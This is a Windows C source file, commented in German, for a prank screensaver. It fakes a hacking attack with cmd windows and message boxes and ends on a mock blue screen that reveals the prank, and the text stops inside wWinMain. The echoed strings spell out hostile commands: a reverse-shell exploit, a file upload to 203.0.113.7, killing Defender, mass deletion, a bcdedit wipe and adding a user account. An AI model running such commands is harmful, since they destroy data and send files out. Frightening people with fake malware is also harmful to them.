/*
 * FAKE-HACK-PRANK (Windows) - reiner Spass, veraendert NICHTS am Rechner.
 *
 * Funktionsweise wie der alte Bubbles-Bildschirmschoner:
 *   1. Beim Start wird EIN Schnappschuss des echten Bildschirms gemacht (nur im Speicher).
 *   2. Der Schnappschuss wird als Vollbild angezeigt -> sieht aus wie der normale Bildschirm
 *      mit den schon geoeffneten Dateien.
 *   3. Darauf oeffnen sich vier echte cmd-Fenster (hacken / hochladen / Programme
 *      loeschen / Dateien beschaedigen - nur echo-Zeilen) und viele Windows-Meldungsfenster.
 *   4. Am Ende: Bildschirm wird schwarz, dann Blue Screen im Win10-Look; die Aufloesung
 *      steht im unteren Textfeld mit eigenem Stoppcode PRANK_ERFOLGREICH_DURCHGEFUEHRT.
 *
 * Es werden nur Dateinamen gelesen (FindFirstFile, damit die Fake-Loeschmeldungen echte Namen zeigen);
 * nichts wird geoeffnet/geloescht/geschrieben/gesendet, kein Netzwerk, keine Registry,
 * kein Autostart. Der Schnappschuss liegt nur im Arbeitsspeicher und wird nie gespeichert.
 *
 * Notausgang: Esc (springt zur Aufloesung, nochmal Esc/Taste/Klick beendet).
 * Spaetestens nach ca. 150 Sekunden beendet sich das Programm von selbst.
 *
 * Bauen:  siehe build.sh
 */
#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdlib.h>
#include <wchar.h>

#ifndef MOD_NOREPEAT
#define MOD_NOREPEAT 0x4000
#endif
#ifndef CAPTUREBLT
#define CAPTUREBLT 0x40000000
#endif

static HWND g_main;
static HBITMAP g_snap;
static int g_w, g_h;
static volatile LONG g_stage = 0;   /* 0 Schnappschuss, 1 schwarz, 2 Blue Screen */
static volatile LONG g_skip = 0;
#define NTERM 6
static HANDLE g_cmd[NTERM];

static CRITICAL_SECTION g_cs;
static volatile LONG g_pct = 0;

#define MAXBOX 24
static HWND g_boxes[MAXBOX];
static int g_nbox = 0;

/* ---------- Meldungsfenster (echte Windows-MessageBox, frei positioniert) ---------- */
typedef struct { wchar_t t[96], m[320]; UINT flags; int x, y; int done; HHOOK hook; } BOX;
static DWORD g_tls = TLS_OUT_OF_INDEXES;

static LRESULT CALLBACK cbtProc(int code, WPARAM w, LPARAM l)
{
    BOX *b = (BOX *)TlsGetValue(g_tls);
    if (b && code == HCBT_ACTIVATE && !b->done) {
        HWND h = (HWND)w;
        b->done = 1;
        SetWindowPos(h, HWND_TOPMOST, b->x, b->y, 0, 0, SWP_NOSIZE | SWP_NOACTIVATE);
        EnterCriticalSection(&g_cs);
        if (g_nbox < MAXBOX) g_boxes[g_nbox++] = h;
        LeaveCriticalSection(&g_cs);
    }
    return CallNextHookEx(b ? b->hook : NULL, code, w, l);
}

static DWORD WINAPI boxThread(LPVOID p)
{
    BOX *b = (BOX *)p;
    TlsSetValue(g_tls, b);
    b->hook = SetWindowsHookExW(WH_CBT, cbtProc, NULL, GetCurrentThreadId());
    MessageBoxW(NULL, b->m, b->t, b->flags | MB_OK | MB_TOPMOST);
    if (b->hook) UnhookWindowsHookEx(b->hook);
    TlsSetValue(g_tls, NULL);
    free(b);
    return 0;
}

/* px/py = Mitte des Fensters in Prozent der Bildschirmgroesse */
static void box(const wchar_t *title, const wchar_t *msg, UINT icon, int px, int py)
{
    BOX *b = (BOX *)calloc(1, sizeof(BOX));
    if (!b) return;
    wcsncpy(b->t, title, 95);
    wcsncpy(b->m, msg, 319);
    b->flags = icon;
    b->x = g_w * px / 100 - 200; if (b->x < 0) b->x = 0;
    b->y = g_h * py / 100 - 80;  if (b->y < 0) b->y = 0;
    HANDLE th = CreateThread(NULL, 0, boxThread, b, 0, NULL);
    if (th) CloseHandle(th); else free(b);
}

static void closeBoxes(void)
{
    EnterCriticalSection(&g_cs);
    for (int i = 0; i < g_nbox; i++)
        if (IsWindow(g_boxes[i])) PostMessageW(g_boxes[i], WM_CLOSE, 0, 0);
    g_nbox = 0;
    LeaveCriticalSection(&g_cs);
}

/* ---------- Dateinamen vom PC (NUR NAMEN LESEN, nichts wird geoeffnet/veraendert/gesendet) ---------- */
#define MAXF 500
#define MAXPG 160
static wchar_t (*g_files)[MAX_PATH];  static int g_nfiles = 0;   /* Benutzerdateien */
static wchar_t (*g_progs)[MAX_PATH];  static int g_nprogs = 0;   /* Programmdateien (.exe) */
static int g_visited = 0;

/* nur Namen ohne cmd-Sonderzeichen verwenden */
static int safeName(const wchar_t *n)
{
    for (; *n; n++) if (wcschr(L"&|<>^%!\"()", *n) || *n < 32) return 0;
    return 1;
}

static void collect(const wchar_t *dir, int depth, int exeOnly, wchar_t (*out)[MAX_PATH], int *n, int max)
{
    wchar_t pat[MAX_PATH];
    if (wcslen(dir) > 200) return;
    wcscpy(pat, dir); wcscat(pat, L"\\*");
    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW(pat, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (*n >= max || g_visited++ > 6000) break;
        if (fd.cFileName[0] == L'.' || !safeName(fd.cFileName)) continue;
        if (fd.dwFileAttributes & (FILE_ATTRIBUTE_REPARSE_POINT | FILE_ATTRIBUTE_SYSTEM)) continue;
        wchar_t full[MAX_PATH];
        if (wcslen(dir) + wcslen(fd.cFileName) + 2 >= MAX_PATH) continue;
        wcscpy(full, dir); wcscat(full, L"\\"); wcscat(full, fd.cFileName);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (depth > 0) collect(full, depth - 1, exeOnly, out, n, max);
        } else {
            size_t l = wcslen(fd.cFileName);
            if (exeOnly && !(l > 4 && _wcsicmp(fd.cFileName + l - 4, L".exe") == 0)) continue;
            wcscpy(out[(*n)++], full);
        }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
}

static void collectAll(void)
{
    g_files = (wchar_t (*)[MAX_PATH])calloc(MAXF, sizeof(wchar_t[MAX_PATH]));
    g_progs = (wchar_t (*)[MAX_PATH])calloc(MAXPG, sizeof(wchar_t[MAX_PATH]));
    if (!g_files || !g_progs) return;
    wchar_t up[MAX_PATH], d[MAX_PATH], pf[MAX_PATH];
    static const wchar_t *sub[] = { L"Documents", L"Desktop", L"Downloads", L"Pictures", L"Videos", L"Music" };
    if (GetEnvironmentVariableW(L"USERPROFILE", up, MAX_PATH) && wcslen(up) < 150) {
        for (int i = 0; i < 6; i++) {
            wcscpy(d, up); wcscat(d, L"\\"); wcscat(d, sub[i]);
            collect(d, 2, 0, g_files, &g_nfiles, MAXF);
        }
    }
    g_visited = 0;
    if (GetEnvironmentVariableW(L"ProgramFiles", pf, MAX_PATH)) collect(pf, 3, 1, g_progs, &g_nprogs, MAXPG);
}

/* ---------- Kommandozeilen der Fake-Terminals (nur echo, nichts wird ausgefuehrt) ---------- */
typedef struct { wchar_t *b; size_t n, cap; int cnt; } SB;
#define CMDMAX 7600       /* cmd.exe /k erlaubt ca. 8191 Zeichen */
static unsigned g_rng = 2463534242u;
static unsigned rnd32(void) { g_rng ^= g_rng << 13; g_rng ^= g_rng >> 17; g_rng ^= g_rng << 5; return g_rng; }

static int sbRoom(SB *s, size_t need) { return s->n + need < CMDMAX; }
static void sbRaw(SB *s, const wchar_t *t) { size_t l = wcslen(t); if (!sbRoom(s, l)) return; wcscpy(s->b + s->n, t); s->n += l; }
static void sbDelay(SB *s) { sbRaw(s, L" & ping -n 2 127.0.0.1 >nul"); }
/* eine echo-Zeile; Sonderzeichen werden durch _ ersetzt; nach je 5 Zeilen kurze Pause (schnelles Streaming) */
static void sbLine(SB *s, const wchar_t *t)
{
    size_t l = wcslen(t);
    if (!sbRoom(s, l + 80)) return;
    sbRaw(s, L" & echo ");
    for (; *t; t++) {
        wchar_t c = *t;
        if (c == L'"') continue;
        if (wcschr(L"&|<>^%!", c)) c = L'_';
        s->b[s->n++] = c; s->b[s->n] = 0;
    }
    if (++s->cnt % 5 == 0) sbDelay(s);
}
static void sbLinePath(SB *s, const wchar_t *pre, const wchar_t *path)
{
    wchar_t t[MAX_PATH + 64]; wcscpy(t, pre); wcsncat(t, path, MAX_PATH);
    sbLine(s, t);
}
static void sbCmd(SB *s, const wchar_t *c)
{
    if (!sbRoom(s, wcslen(c) + 90)) return;
    sbRaw(s, L" & echo C:\\Windows\\System32^>");
    for (; *c; c++) { wchar_t ch = *c; if (ch == L'"') continue; if (wcschr(L"&|<>^%!", ch)) ch = L'_'; s->b[s->n++] = ch; s->b[s->n] = 0; }
    sbDelay(s);
}

static const wchar_t *ERRS[] = {
    L"FEHLER: Zugriff verweigert (0x80070005)",
    L"FEHLER: Der Prozess kann nicht auf die Datei zugreifen, da sie von einem anderen Prozess verwendet wird.",
    L"FEHLER: Das System kann die angegebene Datei nicht finden. (0x80070002)",
    L"FATAL: Speicherzugriffsfehler (c0000005)",
    L"FEHLER: Ungueltiger Handle (0x80070006)",
    L"FEHLER: Das Dateisystem ist beschaedigt (0xC0000102)",
    L"FEHLER: Datentraegerfehler: Sektor nicht lesbar (0xC000009C)",
    L"WARNUNG: Pruefsumme stimmt nicht ueberein",
    L"FATAL: Unbehandelte Ausnahme (0xC0000374)",
    L"FEHLER: Netzwerkpfad nicht gefunden (0x80070035)",
    L"FEHLER: Ein Geraet, das mit dem System verbunden ist, funktioniert nicht. (0x8007001F)",
    L"FEHLER: Es ist nicht genug Speicherplatz vorhanden. (0x80070070)",
    L"FATAL: STOP 0x0000007E",
    L"FEHLER: Treiber hat ungueltigen Zustand gemeldet (0xC0000221)",
    L"FEHLER: Zeitueberschreitung beim Schreibvorgang (0x80070079)",
};
#define NERR ((int)(sizeof ERRS / sizeof ERRS[0]))
static void sbErr(SB *s)
{
    wchar_t t[160], h[16]; wsprintfW(h, L"0x%08X", rnd32());
    wsprintfW(t, L"%ls [%ls]", ERRS[rnd32() % NERR], h);
    sbLine(s, t);
}

static const wchar_t *SYSF[] = { L"kernel32.dll", L"ntdll.dll", L"user32.dll", L"gdi32.dll", L"advapi32.dll", L"shell32.dll", L"ntoskrnl.exe",
    L"win32k.sys", L"ntfs.sys", L"tcpip.sys", L"disk.sys", L"storport.sys", L"explorer.exe", L"winlogon.exe", L"lsass.exe", L"svchost.exe", L"hal.dll" };
#define NSYS ((int)(sizeof SYSF / sizeof SYSF[0]))
static const wchar_t *FAKEF[] = { L"C:\\Users\\Benutzer\\Documents\\Bewerbung_final.docx", L"C:\\Users\\Benutzer\\Documents\\Steuererklaerung_2025.pdf",
    L"C:\\Users\\Benutzer\\Pictures\\Urlaub_2025\\IMG_0412.jpg", L"C:\\Users\\Benutzer\\Downloads\\Zeugnisse_Scan.pdf", L"C:\\Users\\Benutzer\\Videos\\Familie_Video.mp4" };
static const wchar_t *FAKEP[] = { L"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", L"C:\\Program Files\\Mozilla Firefox\\firefox.exe",
    L"C:\\Program Files\\VideoLAN\\VLC\\vlc.exe", L"C:\\Program Files\\7-Zip\\7z.exe", L"C:\\Program Files\\Discord\\Discord.exe" };
static const wchar_t *anyFile(void) { return g_nfiles ? g_files[rnd32() % g_nfiles] : FAKEF[rnd32() % 5]; }
static const wchar_t *anyProg(void)  { return g_nprogs ? g_progs[rnd32() % g_nprogs] : FAKEP[rnd32() % 5]; }

/* Kopf: cmd /k, Titel, Standardfarben (weiss auf schwarz) */
static void sbHead(SB *s, const wchar_t *title)
{
    wchar_t t[160]; wsprintfW(t, L"cmd.exe /k \"title Administrator: Eingabeaufforderung%ls & color 0F & cls", title);
    s->n = 0; s->cnt = 0; sbRaw(s, t);
}
static void sbEnd(SB *s) { sbRaw(s, L"\""); }

static void buildTerm(int kind, SB *s)
{
    wchar_t t[MAX_PATH + 80];
    sbHead(s, L"");
    int guard = 0;
    switch (kind) {
    case 0: /* hacken */
        sbCmd(s, L"nmap -sS -sV -p- -T4 192.168.0.1");
        sbLine(s, L"Starting Nmap 7.94 ( https://nmap.org )"); sbLine(s, L"Nmap scan report for 192.168.0.1");
        sbLine(s, L"PORT      STATE SERVICE       VERSION");
        sbLine(s, L"135/tcp   open  msrpc         Microsoft Windows RPC"); sbLine(s, L"139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn");
        sbLine(s, L"445/tcp   open  microsoft-ds  Microsoft Windows 10 microsoft-ds"); sbLine(s, L"3389/tcp  open  ms-wbt-server Microsoft Terminal Services");
        sbCmd(s, L"exploit.exe -t 192.168.0.1 -p 445 --payload windows/x64/shell_reverse_tcp");
        sbLine(s, L"[*] Starting reverse handler on 192.168.0.23:4444"); sbLine(s, L"[*] Sending stage (201283 bytes) to 192.168.0.1");
        sbLine(s, L"[+] Command shell session 1 opened"); sbLine(s, L"[+] Rechte erweitert: NT AUTHORITY\\SYSTEM"); sbErr(s);
        while (s->n < CMDMAX - 400 && guard++ < 60) {
            wsprintfW(t, L"[*] Dumping hash %04X:%08x%08x%08x%08x", rnd32() & 0xFFFF, rnd32(), rnd32(), rnd32(), rnd32()); sbLine(s, t);
            if (guard % 6 == 0) sbErr(s);
            if (guard % 12 == 0) { sbCmd(s, L"net user svc_update Kennwort123! /add"); sbLine(s, L"Der Befehl wurde erfolgreich ausgefuehrt."); }
        }
        break;
    case 1: /* Upload */
        sbCmd(s, L"tar -cf beute.tar Dokumente Fotos Downloads Desktop");
        for (int i = 0; i < 14; i++) sbLinePath(s, L"", anyFile());
        sbCmd(s, L"curl -T beute.tar ftp://203.0.113.7/eingang/");
        sbLine(s, L"  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current");
        for (int i = 10; i <= 100; i += 10) { wsprintfW(t, L"%3d  842M  %3d  %dM      0  3126k  0:04:%02d", i, i, 842 * i / 100, 60 - i / 2); sbLine(s, t); }
        sbLine(s, L"226 Transfer complete.");
        while (s->n < CMDMAX - 500 && guard++ < 40) {
            wcscpy(t, L"copy \""); wcsncat(t, anyFile(), MAX_PATH); wcscat(t, L"\" \\\\203.0.113.7\\eingang\\");
            sbCmd(s, t); sbLine(s, L"        1 Datei(en) kopiert.");
            if (guard % 3 == 0) sbErr(s);
        }
        break;
    case 2: /* Programme loeschen */
        sbCmd(s, L"taskkill /f /im MsMpEng.exe"); sbLine(s, L"ERFOLGREICH: Der Prozess \"MsMpEng.exe\" mit PID 3412 wurde beendet.");
        sbCmd(s, L"del /f /s /q \"C:\\Program Files\\*\"");
        while (s->n < CMDMAX - 700 && guard++ < 70) {
            sbLinePath(s, L"Geloescht: ", anyProg());
            if (guard % 5 == 0) sbErr(s);
        }
        sbCmd(s, L"rd /s /q \"C:\\Windows\\System32\\drivers\""); sbLine(s, L"Geloescht: C:\\Windows\\System32\\drivers\\ntfs.sys"); sbErr(s);
        break;
    case 3: /* Dateien beschaedigen */
        sbCmd(s, L"corrupt.exe --target C:\\Windows\\System32 --mode random --bytes 4096");
        sbLine(s, L"[*] Zielverzeichnis: C:\\Windows\\System32 (4 812 Dateien)");
        while (s->n < CMDMAX - 900 && guard++ < 60) {
            wsprintfW(t, L"Schreibe 4096 Byte in %ls ... OK", SYSF[rnd32() % NSYS]); sbLine(s, t);
            wsprintfW(t, L"0x%04X: %02X %02X %02X %02X  ->  %02X %02X %02X %02X", rnd32() & 0xFFFF, 77, 90, 144, 0, rnd32() & 255, rnd32() & 255, rnd32() & 255, rnd32() & 255); sbLine(s, t);
            if (guard % 7 == 0) sbErr(s);
        }
        sbCmd(s, L"chkdsk C: /f"); sbLine(s, L"Der Datentraeger enthaelt Fehler. Die Fehler konnten nicht behoben werden.");
        sbCmd(s, L"bcdedit /delete {current} /f"); sbLine(s, L"Der Vorgang wurde erfolgreich beendet.");
        break;
    case 4: /* echte Benutzerdateien "loeschen" (nur Anzeige!) */
        sbCmd(s, L"del /f /s /q C:\\Users\\Benutzer\\*");
        while (s->n < CMDMAX - 600 && guard++ < 90) {
            sbLinePath(s, L"Geloescht: ", anyFile());
            if (guard % 6 == 0) sbErr(s);
        }
        sbCmd(s, L"cipher /w:C:\\"); sbLine(s, L"Ueberschreibe freien Speicher ..."); sbErr(s);
        break;
    default: /* Ereignisprotokoll */
        sbCmd(s, L"wevtutil qe System /c:60 /f:text /rd:true");
        while (s->n < CMDMAX - 400 && guard++ < 70) {
            wsprintfW(t, L"14:%02u:%02u [KRITISCH] %ls", rnd32() % 60, rnd32() % 60, ERRS[rnd32() % NERR]); sbLine(s, t);
        }
        break;
    }
    sbEnd(s);
}

static void startTerm(int idx, int px, int py)
{
    static const wchar_t *tt[] = { L"", L"", L"", L"", L"", L"" };
    (void)tt;
    wchar_t *cl = (wchar_t *)calloc(CMDMAX + 400, sizeof(wchar_t));
    if (!cl) return;
    SB sb = { cl, 0, CMDMAX + 400, 0 };
    buildTerm(idx, &sb);
    STARTUPINFOW si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof si); ZeroMemory(&pi, sizeof pi);
    si.cb = sizeof si;
    si.dwFlags = STARTF_USEPOSITION | STARTF_USESIZE;
    si.dwX = g_w * px / 100; si.dwY = g_h * py / 100;
    si.dwXSize = g_w * 36 / 100; si.dwYSize = g_h * 34 / 100;
    if (CreateProcessW(NULL, cl, NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        g_cmd[idx] = pi.hProcess;
    }
    free(cl);
}

static void killCmd(void)
{
    for (int i = 0; i < NTERM; i++)
        if (g_cmd[i]) { TerminateProcess(g_cmd[i], 0); CloseHandle(g_cmd[i]); g_cmd[i] = NULL; }
}

/* ---------- Zeichnen ---------- */
static void textBox(HDC dc, const wchar_t *s, RECT *r, int h, COLORREF c, int weight, const wchar_t *face, UINT fmt)
{
    HFONT f = CreateFontW(-h, 0, 0, 0, weight, 0, 0, 0, DEFAULT_CHARSET, 0, 0, CLEARTYPE_QUALITY, 0, face);
    HGDIOBJ o = SelectObject(dc, f);
    SetTextColor(dc, c); SetBkMode(dc, TRANSPARENT);
    DrawTextW(dc, s, -1, r, fmt | DT_NOPREFIX | DT_WORDBREAK);
    SelectObject(dc, o); DeleteObject(f);
}

/* Win10-Blue-Screen-Look. Die Aufloesung steht im unteren Textfeld, daneben ein dekorativer
 * Pseudo-QR-Code (kein echter QR, ohne Funktion). */
static void drawBsod(HDC dc)
{
    int w = g_w, h = g_h, x = w * 86 / 1000;
    HBRUSH bg = CreateSolidBrush(RGB(0, 120, 215));
    RECT all = { 0, 0, w, h }; FillRect(dc, &all, bg); DeleteObject(bg);
    COLORREF white = RGB(255, 255, 255);

    RECT r0 = { x, h * 6 / 100, x + w / 2, h * 36 / 100 };
    textBox(dc, L":(", &r0, h * 22 / 100, white, FW_LIGHT, L"Segoe UI", DT_LEFT | DT_SINGLELINE);
    RECT r1 = { x, h * 37 / 100, x + w * 62 / 100, h * 52 / 100 };
    textBox(dc, L"Auf Ihrem PC ist ein Problem aufgetreten, und der PC muss neu gestartet werden. "
                L"Wir sammeln nur einige Fehlerinformationen, und dann wird der Neustart f\u00fcr Sie ausgef\u00fchrt.",
            &r1, h * 34 / 1000, white, FW_LIGHT, L"Segoe UI", DT_LEFT);
    wchar_t pc[64]; wsprintfW(pc, L"%ld %% abgeschlossen", (long)g_pct);
    RECT r2 = { x, h * 56 / 100, x + w / 2, h * 62 / 100 };
    textBox(dc, pc, &r2, h * 34 / 1000, white, FW_LIGHT, L"Segoe UI", DT_LEFT | DT_SINGLELINE);

    /* dekorativer Pseudo-QR */
    int cell = h * 11 / 100 / 29; if (cell < 2) cell = 2;
    int qx = x, qy = h * 66 / 100, qs = cell * 29 + 8;
    HBRUSH wb = CreateSolidBrush(white), bb = CreateSolidBrush(RGB(0, 120, 215));
    RECT qr = { qx, qy, qx + qs, qy + qs }; FillRect(dc, &qr, wb);
    unsigned s = 12345u;
    for (int yy = 0; yy < 29; yy++) for (int xx = 0; xx < 29; xx++) {
        int inF = (xx < 8 && yy < 8) || (xx > 20 && yy < 8) || (xx < 8 && yy > 20);
        s = s * 1103515245u + 12345u;
        if (!inF && ((s >> 16) & 1)) {
            RECT c = { qx + 4 + xx * cell, qy + 4 + yy * cell, qx + 4 + (xx + 1) * cell, qy + 4 + (yy + 1) * cell };
            FillRect(dc, &c, bb);
        }
    }
    int fx[3] = { 0, 22, 0 }, fy[3] = { 0, 0, 22 };
    for (int i = 0; i < 3; i++) {
        RECT o = { qx + 4 + fx[i] * cell, qy + 4 + fy[i] * cell, qx + 4 + (fx[i] + 7) * cell, qy + 4 + (fy[i] + 7) * cell };
        FillRect(dc, &o, bb);
        RECT m = { o.left + cell, o.top + cell, o.right - cell, o.bottom - cell }; FillRect(dc, &m, wb);
        RECT n = { o.left + 2 * cell, o.top + 2 * cell, o.right - 2 * cell, o.bottom - 2 * cell }; FillRect(dc, &n, bb);
    }
    DeleteObject(wb); DeleteObject(bb);

    /* unteres Textfeld mit der Aufloesung */
    int tx = qx + qs + w * 14 / 1000;
    RECT r3 = { tx, qy - 2, tx + w * 52 / 100, qy + h * 9 / 100 };
    textBox(dc, L"Das war nur ein Prank! Dein PC ist v\u00f6llig in Ordnung \u2013 es wurde nichts gel\u00f6scht, "
                L"gelesen oder ver\u00e4ndert. Alle Fenster, Terminals und Meldungen eben waren nur Show.",
            &r3, h * 21 / 1000, white, FW_SEMIBOLD, L"Segoe UI", DT_LEFT);
    RECT r4 = { tx, qy + h * 9 / 100, tx + w * 52 / 100, qy + h * 15 / 100 };
    textBox(dc, L"Wenn du dich erschreckt hast, gib diese Informationen an den Prankster weiter. "
                L"Eine Taste beendet diesen Bildschirm.",
            &r4, h * 21 / 1000, white, FW_NORMAL, L"Segoe UI", DT_LEFT);
    RECT r5 = { tx, qy + h * 15 / 100, tx + w * 52 / 100, qy + h * 19 / 100 };
    textBox(dc, L"Stoppcode: PRANK_ERFOLGREICH_DURCHGEFUEHRT (0xFA4E0001)",
            &r5, h * 21 / 1000, white, FW_SEMIBOLD, L"Segoe UI", DT_LEFT);
}

static void paint(HDC hdc)
{
    HDC mem = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc, g_w, g_h);
    HGDIOBJ old = SelectObject(mem, bmp);
    LONG st = g_stage;
    if (st == 0) {
        if (g_snap) {
            HDC s = CreateCompatibleDC(hdc);
            HGDIOBJ o2 = SelectObject(s, g_snap);
            BitBlt(mem, 0, 0, g_w, g_h, s, 0, 0, SRCCOPY);
            SelectObject(s, o2); DeleteDC(s);
        } else {
            RECT all = { 0, 0, g_w, g_h }; FillRect(mem, &all, (HBRUSH)GetStockObject(BLACK_BRUSH));
        }
    } else if (st == 1) {
        RECT all = { 0, 0, g_w, g_h }; FillRect(mem, &all, (HBRUSH)GetStockObject(BLACK_BRUSH));
    } else drawBsod(mem);
    BitBlt(hdc, 0, 0, g_w, g_h, mem, 0, 0, SRCCOPY);
    SelectObject(mem, old); DeleteObject(bmp); DeleteDC(mem);
}

/* ---------- Ablauf ---------- */
static int wait_ms(int ms)
{
    DWORD end = GetTickCount() + (DWORD)ms;
    while ((LONG)(GetTickCount() - end) < 0) {
        if (g_skip) return 0;
        Sleep(30);
    }
    return g_skip ? 0 : 1;
}
#define W(ms) do { if (!wait_ms(ms)) goto reveal; } while (0)

/* Ereignisse: ms nach Start der Hauptphase; kind 0 = Meldung, 1..6 = Terminal starten */
typedef struct { int ms, kind; const wchar_t *t, *m; UINT icon; int px, py; } EVT;
static const EVT EV[] = {
    {  1500, 1, 0, 0, 0, 1, 3 },
    {  9000, 0, L"Warnung !", L"Dein Computer wurde von einem Virus infiziert.", MB_ICONERROR, 38, 32 },
    {  9500, 2, 0, 0, 0, 62, 4 },
    { 14000, 3, 0, 0, 0, 3, 52 },
    { 15000, 0, L"Sicherheitswarnung", L"Ein nicht autorisierter Remotezugriff wurde auf diesem Computer erkannt.", MB_ICONWARNING, 62, 46 },
    { 20000, 0, L"Echtzeitschutz", L"Der Echtzeitschutz wurde deaktiviert. Ihr Computer ist nicht mehr gesch\u00fctzt.", MB_ICONWARNING, 25, 56 },
    { 20000, 4, 0, 0, 0, 63, 46 },
    { 25000, 0, L"Task-Manager", L"Der Task-Manager wurde vom Administrator deaktiviert.", MB_ICONERROR, 68, 24 },
    { 26000, 5, 0, 0, 0, 33, 60 },
    { 29000, 0, L"Fehler", L"Das Programm \"explorer.exe\" reagiert nicht mehr.", MB_ICONERROR, 45, 62 },
    { 32000, 6, 0, 0, 0, 36, 6 },
    { 33000, 0, L"Datentr\u00e4gerfehler", L"Der Datentr\u00e4ger C: kann nicht gelesen werden. Das Dateisystem ist besch\u00e4digt.", MB_ICONERROR, 30, 34 },
    { 37000, 0, L"Netzwerk", L"Die Verbindung zum Netzwerk wurde unterbrochen. Es wurde eine Verbindung zu 203.0.113.7 hergestellt.", MB_ICONWARNING, 64, 60 },
    { 41000, 0, L"Dokumente", L"Die Datei \"Bewerbung_final.docx\" kann nicht ge\u00f6ffnet werden, da sie besch\u00e4digt ist.", MB_ICONERROR, 34, 16 },
    { 45000, 0, L"Systemfehler", L"Die Datei C:\\Windows\\System32\\config\\SYSTEM ist besch\u00e4digt oder fehlt.", MB_ICONERROR, 55, 30 },
    { 49000, 0, L"Firewall", L"Die Firewall wurde deaktiviert. Ein unbekanntes Programm hat \u00c4nderungen vorgenommen.", MB_ICONWARNING, 24, 48 },
    { 52000, 0, L"Kritischer Fehler", L"Der Computer muss neu gestartet werden. Nicht gespeicherte Daten gehen verloren.", MB_ICONERROR, 48, 40 },
};

static DWORD WINAPI script(LPVOID u)
{
    (void)u;
    collectAll();            /* nur Dateinamen lesen */
    W(3000);
    DWORD t0 = GetTickCount();
    for (int i = 0; i < (int)(sizeof EV / sizeof EV[0]); i++) {
        int rest = EV[i].ms - (int)(GetTickCount() - t0);
        if (rest > 0) W(rest);
        if (EV[i].kind == 0) box(EV[i].t, EV[i].m, EV[i].icon, EV[i].px, EV[i].py);
        else startTerm(EV[i].kind - 1, EV[i].px, EV[i].py);
    }
    { int rest = 56000 - (int)(GetTickCount() - t0); if (rest > 0) W(rest); }

    /* Bildschirm wird schwarz, dann Blue Screen */
    closeBoxes(); killCmd();
    SetWindowPos(g_main, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    InterlockedExchange(&g_stage, 1);
    InvalidateRect(g_main, NULL, FALSE);
    W(1800);
    InterlockedExchange(&g_pct, 0);
    InterlockedExchange(&g_stage, 2);
    InvalidateRect(g_main, NULL, FALSE);
    SetForegroundWindow(g_main);
    {
        long p = 0;
        while (p < 100) {
            if (g_skip) break;
            Sleep(180 + (GetTickCount() % 450));
            p += 1 + (GetTickCount() % 5); if (p > 100) p = 100;
            InterlockedExchange(&g_pct, p);
            InvalidateRect(g_main, NULL, FALSE);
        }
    }
    goto done;

reveal:
    closeBoxes(); killCmd();
    SetWindowPos(g_main, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    InterlockedExchange(&g_pct, 100);
    InterlockedExchange(&g_stage, 2);
    InvalidateRect(g_main, NULL, FALSE);
    SetForegroundWindow(g_main);
done:
    InterlockedExchange(&g_pct, 100);
    InvalidateRect(g_main, NULL, FALSE);
    return 0;
}

/* ---------- Hauptfenster ---------- */
static void quit(void)
{
    killCmd();
    UnregisterHotKey(NULL, 1);
    ExitProcess(0);
}

static LRESULT CALLBACK wndProc(HWND h, UINT m, WPARAM w, LPARAM l)
{
    switch (m) {
    case WM_PAINT: { PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps); paint(dc); EndPaint(h, &ps); return 0; }
    case WM_ERASEBKGND: return 1;
    case WM_TIMER: quit(); return 0;                         /* Sicherheits-Timeout */
    case WM_KEYDOWN: case WM_LBUTTONDOWN: case WM_RBUTTONDOWN:
        if (g_stage == 2) quit();
        if (m == WM_KEYDOWN && w == VK_ESCAPE) InterlockedExchange(&g_skip, 1);
        return 0;
    case WM_SETCURSOR: SetCursor(LoadCursor(NULL, IDC_ARROW)); return TRUE;
    }
    return DefWindowProcW(h, m, w, l);
}

int WINAPI wWinMain(HINSTANCE hi, HINSTANCE hp, LPWSTR cmd, int show)
{
    (void)hp; (void)show;
    /* Als Bildschirmschoner: /c = Einstellungen, /p = Vorschau */
    if (cmd && (wcsstr(cmd, L"/c") || wcsstr(cmd, L"/C"))) {
        MessageBoxW(NULL, L"Dieser Bildschirmschoner hat keine Einstellungen.\nEs ist ein harmloser Prank.", L"Fake-Hack-Prank", MB_OK | MB_ICONINFORMATION);
        return 0;
    }
    if (cmd && (wcsstr(cmd, L"/p") || wcsstr(cmd, L"/P"))) return 0;

    InitializeCriticalSection(&g_cs);
    g_tls = TlsAlloc();
    SetProcessDPIAware();
    g_w = GetSystemMetrics(SM_CXSCREEN);
    g_h = GetSystemMetrics(SM_CYSCREEN);

    /* Schnappschuss des echten Bildschirms - nur im Arbeitsspeicher */
    HDC scr = GetDC(NULL);
    HDC mem = CreateCompatibleDC(scr);
    g_snap = CreateCompatibleBitmap(scr, g_w, g_h);
    if (g_snap) {
        HGDIOBJ o = SelectObject(mem, g_snap);
        BitBlt(mem, 0, 0, g_w, g_h, scr, 0, 0, SRCCOPY | CAPTUREBLT);
        SelectObject(mem, o);
    }
    DeleteDC(mem); ReleaseDC(NULL, scr);

    WNDCLASSW wc; ZeroMemory(&wc, sizeof wc);
    wc.lpfnWndProc = wndProc; wc.hInstance = hi; wc.lpszClassName = L"FakeHackPrank";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);
    g_main = CreateWindowExW(WS_EX_TOOLWINDOW, wc.lpszClassName, L"", WS_POPUP,
                             0, 0, g_w, g_h, NULL, NULL, hi, NULL);
    ShowWindow(g_main, SW_SHOW);
